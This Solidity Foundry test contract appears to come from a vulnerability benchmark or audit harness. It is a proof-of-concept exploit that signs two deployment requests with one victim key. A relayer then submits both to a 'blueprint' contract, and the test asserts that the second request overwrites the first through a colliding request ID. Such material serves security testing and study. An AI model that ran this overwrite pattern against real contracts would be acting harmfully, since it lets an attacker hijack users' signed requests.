// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L05_r1 is ExhibitHarness {
    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);
        _victim(signer);
        _attacker(relayer);

        bytes32 pid = projectId;
        string memory prop1 = "proposal-one";
        string memory url1 = "https://one.example";
        string memory prop2 = "proposal-two";
        string memory url2 = "https://two.example";

        bytes memory sig1 = _sign(pk, pid, prop1, url1);
        bytes memory sig2 = _sign(pk, pid, prop2, url2);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop1, url1, sig1);

        bool secondOk;
        bytes32 req2;
        try blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop2, url2, sig2) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();

        assertTrue(secondOk, "second signed request reverted; no overwrite");
        assertEq(req1, req2, "request IDs did not collide");
    }
}
